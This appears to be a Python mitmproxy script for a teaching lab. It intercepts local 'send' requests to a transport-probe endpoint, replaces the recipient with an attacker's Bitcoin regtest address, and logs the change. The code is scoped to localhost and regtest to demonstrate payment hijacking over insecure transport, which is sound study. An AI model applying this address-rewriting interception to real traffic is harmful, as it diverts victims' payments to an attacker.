"""Lab 3 only: observe/modify a local, non-paying transport probe."""
import json
import logging
import os
import re

TARGET = os.environ.get('LAB3_ATTACKER_ADDRESS', '')
HTTP_PORT = int(os.environ.get('LAB_PORT', '8000'))
HTTPS_PORT = int(os.environ.get('LAB_TLS_PORT', '8443'))
if not TARGET.startswith('bcrt1'):
    raise RuntimeError('Set LAB3_ATTACKER_ADDRESS to your regtest C receiving address.')


def request(flow):
    r = flow.request
    if r.host not in ('localhost', '127.0.0.1') or r.port not in (HTTP_PORT, HTTPS_PORT):
        return
    if r.method != 'POST' or r.path.split('?')[0] != '/api/transport-probe':
        return
    try:
        payload = json.loads(r.get_text())
    except (ValueError, UnicodeDecodeError):
        return
    if not isinstance(payload, dict) or payload.get('action') != 'send' or payload.get('node') != 'A':
        return
    original = payload.get('to')
    payload['to'] = TARGET
    r.set_text(json.dumps(payload))
    trace_id = r.headers.get('X-Experiment-ID', '')
    if not re.fullmatch(r'EXP-\d{6,16}', trace_id):
        trace_id = None
    case_id = r.headers.get('X-Transport-Case')
    if case_id not in ('http-direct', 'http-proxy', 'https-direct', 'https-proxy'):
        case_id = None
    # Do not log Authorization, cookies, private keys, or the complete flow.
    flow.metadata['lab3'] = {'trace_id': trace_id, 'case_id': case_id,
                             'original_to': original, 'forwarded_to': TARGET,
                             'amount': payload.get('amount'), 'scheme': r.scheme}
    logging.warning('[LAB3] %s', json.dumps(flow.metadata['lab3']))
